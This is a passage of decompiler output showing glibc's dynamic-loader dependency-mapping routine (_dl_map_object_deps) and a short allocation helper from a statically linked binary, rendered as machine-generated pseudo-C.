      *(byte *)((long)plVar14 + 0x356) = *(byte *)((long)plVar14 + 0x356) | 0x10;
    }
    if (*piVar27 != 0) break;
LAB_004de82f:
    plVar14 = *(long **)(piVar27 + 2);
  } while( true );
  while (piVar27 = *(int **)(piVar27 + 4), piVar27 != (int *)0x0) {
    if (*piVar27 == 0) goto LAB_004de82f;
  }
  iVar9 = 0;
LAB_004dec7a:
  piVar27 = local_4f0;
  plVar14 = local_4d0;
  if (local_448 != local_4e8) {
    local_4a0 = (long *)CONCAT44(local_4a0._4_4_,iVar9);
    *(undefined8 *)(puVar25 + -8) = 0x4dec99;
    local_4a8 = local_4d0;
    FUN_0043c9f0();
    plVar14 = local_4a8;
    iVar9 = (uint)local_4a0;
  }
  if ((*(int *)(in_FS_OFFSET + -0x18) == 0) && ((int)local_4f8 != 0)) {
    *(int *)(in_FS_OFFSET + -0x18) = (int)local_4f8;
  }
  local_4b8 = (int *)plVar14[0x80];
  if (local_4b8 != (int *)0x0) {
    if ((*(byte *)((long)plVar14 + 0x354) & 3) == 2) {
      if (plVar14[0x5f] != 0) {
        *(undefined8 *)(puVar25 + -8) = 0x4df3cd;
        FUN_004200d0("map->l_searchlist.r_list == NULL","dl-deps.c",0x1c8,"_dl_map_object_deps");
      }
    }
    else {
      local_4b8 = (int *)0x0;
    }
  }
  local_4a0 = (long *)CONCAT44(local_4a0._4_4_,iVar9);
  *(undefined8 *)(puVar25 + -8) = 0x4ded1d;
  local_4a8 = plVar14;
  plVar14 = (long *)FUN_0043c4b0((ulong)((uint)local_4c0 * 2 + 1) << 3);
  if (plVar14 == (long *)0x0) {
    lVar18 = local_4a8[1];
    *(undefined8 *)(puVar25 + -8) = 0x4df68b;
    FUN_004b1c30(0xc,lVar18,0,"cannot allocate symbol search list");
  }
  local_4d0 = (long *)(ulong)((uint)local_4c0 + 1);
  *(uint *)(local_4a8 + 0x60) = (uint)local_4c0;
  piVar15 = (int *)((long)local_4d0 * 8);
  plVar28 = plVar14 + (long)local_4d0;
  local_4a8[0x5f] = (long)plVar28;
  if ((int)local_4c8 == 0) {
    uVar19 = 0xffffffff;
    uVar21 = 0;
    do {
      plVar31 = *(long **)(piVar27 + 2);
      uVar11 = (ulong)((int)uVar21 + 1);
      plVar28[uVar21] = (long)plVar31;
      if (local_4a8 == plVar31) {
        uVar19 = uVar21;
      }
      *(byte *)((long)plVar31 + 0x354) = *(byte *)((long)plVar31 + 0x354) & 0x3f;
      piVar27 = *(int **)(piVar27 + 4);
      uVar21 = uVar11;
    } while (piVar27 != (int *)0x0);
  }
  else {
    plVar31 = *(long **)(piVar27 + 2);
    uVar11 = 0;
    uVar19 = 0xffffffff;
    bVar3 = *(byte *)((long)plVar31 + 0x355);
    while( true ) {
      if ((bVar3 & 0x40) == 0) {
        if (local_4a8 == plVar31) {
          uVar19 = uVar11;
        }
        plVar28[uVar11] = (long)plVar31;
        uVar11 = (ulong)((int)uVar11 + 1);
        *(byte *)((long)plVar31 + 0x354) = *(byte *)((long)plVar31 + 0x354) & 0x3f;
        piVar27 = *(int **)(piVar27 + 4);
      }
      else {
        *(int *)(local_4a8 + 0x60) = (int)local_4a8[0x60] + -1;
        *(byte *)((long)plVar31 + 0x354) = *(byte *)((long)plVar31 + 0x354) & 0x3f;
        piVar27 = *(int **)(piVar27 + 4);
      }
      if (piVar27 == (int *)0x0) break;
      plVar31 = *(long **)(piVar27 + 2);
      bVar3 = *(byte *)((long)plVar31 + 0x355);
    }
  }
  puVar5 = (uint *)local_4a8[0x81];
  plVar31 = local_4a8;
  uVar30 = (uint)local_4a0;
  if (puVar5 == (uint *)0x0) {
    puVar16 = (uint *)0x0;
  }
  else {
    if ((int)uVar11 == 0) {
      *(byte *)((long)local_4a8 + 0x354) = *(byte *)((long)local_4a8 + 0x354) & 0x3f;
      if (*puVar5 == 0) goto LAB_004df543;
LAB_004dee12:
      puVar1 = puVar5 + 2;
      local_4e0 = (int *)CONCAT44(local_4e0._4_4_,(int)uVar19);
      puVar16 = (uint *)0x0;
      uVar8 = 0;
      local_4c0 = puVar5 + 4;
      local_4d4 = (uint)local_4a0;
      local_4e8 = (long *)CONCAT44(local_4e8._4_4_,(int)uVar11);
      local_4b0 = local_4a8;
      local_4f8 = plVar14;
      local_4f0 = piVar15;
      local_4c8 = plVar28;
      do {
        while( true ) {
          uVar19 = (ulong)uVar8;
          if (*(byte *)(*(long *)(puVar1 + uVar19 * 2) + 0x354) < 0x40) break;
          uVar32 = *(uint *)(local_4b0 + 0x82);
          *(undefined8 *)(puVar25 + -8) = 0x4deec6;
          local_4a8 = (long *)(uVar19 * 8);
          puVar16 = (uint *)FUN_0043c4b0((ulong)uVar32 * 8 + 8);
          if (puVar16 == (uint *)0x0) break;
          local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar8 + 1);
          *(undefined8 *)(puVar25 + -8) = 0x4deeec;
          thunk_FUN_0043e600(puVar16 + 2,puVar1,local_4a8);
          uVar32 = *puVar5;
          uVar29 = (uint)local_4a0;
          if ((uint)local_4a0 < uVar32) {
            puVar17 = (uint *)((long)local_4a8 + (long)puVar1);
            uVar11 = (ulong)uVar8;
            do {
              uVar21 = uVar11;
              if (*(byte *)(*(long *)(puVar17 + 2) + 0x354) < 0x40) {
                uVar21 = (ulong)((int)uVar11 + 1);
                *(long *)(puVar16 + uVar11 * 2 + 2) = *(long *)(puVar17 + 2);
              }
              puVar17 = puVar17 + 2;
              uVar11 = uVar21;
            } while (puVar17 != local_4c0 + (((uVar32 - 2) - uVar8) + uVar19) * 2);
            uVar29 = ((uVar32 - 1) + (uint)local_4a0) - uVar8;
            uVar8 = (uint)uVar21;
          }
          *puVar16 = uVar8;
          uVar8 = uVar29 + 1;
          if (*puVar5 <= uVar8) goto LAB_004def7a;
        }
        uVar8 = uVar8 + 1;
      } while (uVar8 < *puVar5);
LAB_004def7a:
      uVar11 = (ulong)local_4e8 & 0xffffffff;
      uVar19 = (ulong)local_4e0 & 0xffffffff;
      piVar15 = local_4f0;
      plVar28 = local_4c8;
      plVar31 = local_4b0;
      plVar14 = local_4f8;
      uVar30 = local_4d4;
      if ((int)local_4e8 == 0) goto LAB_004df543;
    }
    else {
      plVar20 = plVar28;
      do {
        lVar18 = *plVar20;
        plVar20 = plVar20 + 1;
        *(byte *)(lVar18 + 0x354) = *(byte *)(lVar18 + 0x354) & 0x3f | 0x40;
      } while (plVar28 + uVar11 != plVar20);
      *(byte *)((long)local_4a8 + 0x354) = *(byte *)((long)local_4a8 + 0x354) & 0x3f;
      if (*puVar5 != 0) goto LAB_004dee12;
      puVar16 = (uint *)0x0;
    }
    plVar20 = plVar28;
    do {
      lVar18 = *plVar20;
      plVar20 = plVar20 + 1;
      *(byte *)(lVar18 + 0x354) = *(byte *)(lVar18 + 0x354) & 0x3f;
    } while (plVar28 + uVar11 != plVar20);
  }
  uVar32 = (uint)uVar19;
  uVar8 = (uint)uVar11;
  if (uVar8 <= uVar32) {
LAB_004df543:
    *(undefined8 *)(puVar25 + -8) = 0x4df562;
    FUN_004200d0("map_index < nlist","dl-deps.c",0x214,"_dl_map_object_deps");
  }
  if (uVar32 == 0) {
    local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar30);
    *(undefined8 *)(puVar25 + -8) = 0x4df376;
    local_4a8 = plVar31;
    thunk_FUN_0043e600(plVar14,plVar28,uVar11 * 8);
    uVar30 = SUB84(local_4a0,0);
    plVar31 = local_4a8;
    goto LAB_004df0e9;
  }
  *plVar14 = plVar28[uVar19];
  if (uVar32 - 1 < 3) {
    piVar15 = (int *)0x0;
LAB_004df1a0:
    do {
      *(undefined8 *)((long)(plVar14 + 1) + (long)piVar15) =
           *(undefined8 *)((long)plVar28 + (long)piVar15);
      piVar15 = piVar15 + 2;
    } while (uVar19 * 8 - (long)piVar15 != 0);
  }
  else {
    if (piVar15 == (int *)0x0) goto LAB_004df1a0;
    lVar18 = 0;
    do {
      uVar6 = ((undefined8 *)((long)plVar28 + lVar18))[1];
      puVar10 = (undefined8 *)((long)plVar14 + lVar18 + 8);
      *puVar10 = *(undefined8 *)((long)plVar28 + lVar18);
      puVar10[1] = uVar6;
      lVar18 = lVar18 + 0x10;
    } while ((uVar19 >> 1) << 4 != lVar18);
    if ((uVar19 & 1) != 0) {
      plVar14[(uVar32 & 0xfffffffe) + 1] = plVar28[uVar32 & 0xfffffffe];
    }
  }
  uVar29 = uVar32 + 1;
  if (uVar29 < uVar8) {
    if ((uVar8 - uVar32) - 2 < 3) {
      lVar18 = 0;
      do {
        *(undefined8 *)((long)plVar14 + lVar18 + (ulong)uVar29 * 8) =
             *(undefined8 *)((long)plVar28 + lVar18 + (ulong)uVar29 * 8);
        lVar18 = lVar18 + 8;
      } while (lVar18 != (ulong)((uVar8 - 2) - uVar32) * 8 + 8);
    }
    else {
      uVar8 = (uVar8 - uVar32) - 1;
      lVar18 = 0;
      do {
        puVar10 = (undefined8 *)((long)plVar14 + lVar18 + ((long)local_4d0 + (ulong)uVar29) * 8);
        uVar6 = puVar10[1];
        puVar2 = (undefined8 *)((long)plVar14 + lVar18 + (ulong)uVar29 * 8);
        *puVar2 = *puVar10;
        puVar2[1] = uVar6;
        lVar18 = lVar18 + 0x10;
      } while (lVar18 != (ulong)(uVar8 >> 1) << 4);
      if ((uVar8 & 1) != 0) {
        uVar29 = (uVar8 & 0xfffffffe) + uVar29;
        plVar14[uVar29] = plVar28[uVar29];
      }
    }
  }
LAB_004df0e9:
  lVar18 = *plVar14;
  local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar30);
  lVar13 = *(long *)(&DAT_00550520 + *(long *)(lVar18 + 0x30) * 0x70);
  *(undefined8 *)(puVar25 + -8) = 0x4df11e;
  local_4a8 = plVar31;
  FUN_004cae80(plVar14,uVar11,lVar13 != lVar18,0);
  plVar14[uVar11] = 0;
  *(byte *)((long)local_4a8 + 0x356) = *(byte *)((long)local_4a8 + 0x356) | 0x10;
  local_4a8[0x80] = (long)plVar14;
  if (puVar16 != (uint *)0x0) {
    lVar18 = local_4a8[0x81];
    local_4a8[0x81] = (long)puVar16;
    *(undefined8 *)(puVar25 + -8) = 0x4df15b;
    FUN_004b74f0(lVar18);
  }
  if (local_4b8 != (int *)0x0) {
    *(undefined8 *)(puVar25 + -8) = 0x4df17a;
    FUN_004b74f0();
  }
  uVar19 = (ulong)local_4a0 & 0xffffffff;
  if ((int)local_4a0 == 0) {
    return;
  }
  if ((int)local_4a0 == -1) {
    uVar19 = 0;
  }
  *(undefined8 *)(puVar25 + -8) = 0x4df719;
  FUN_004b1be0(uVar19,local_498,0);
}

// ---- FUN_004f6c20 @ 004f6c20 ----
void FUN_004f6c20(undefined8 param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  long local_28;
  long local_20;
  
  puVar3 = (undefined8 *)FUN_0043c4b0(0x30);
  uVar2 = _UNK_00519428;
  uVar1 = _DAT_00519420;
  puVar3[4] = 0x7fa;
  *puVar3 = uVar1;
  puVar3[1] = uVar2;
  puVar3[2] = 0;
  puVar3[3] = param_1;
  FUN_004f4ba0(&DAT_00564310,param_1,1,puVar3);
  FUN_004f5fa0(puVar3,&local_28);
  FUN_004f4ba0(&DAT_00564330,local_28,local_20 - local_28,puVar3);
  return;
}
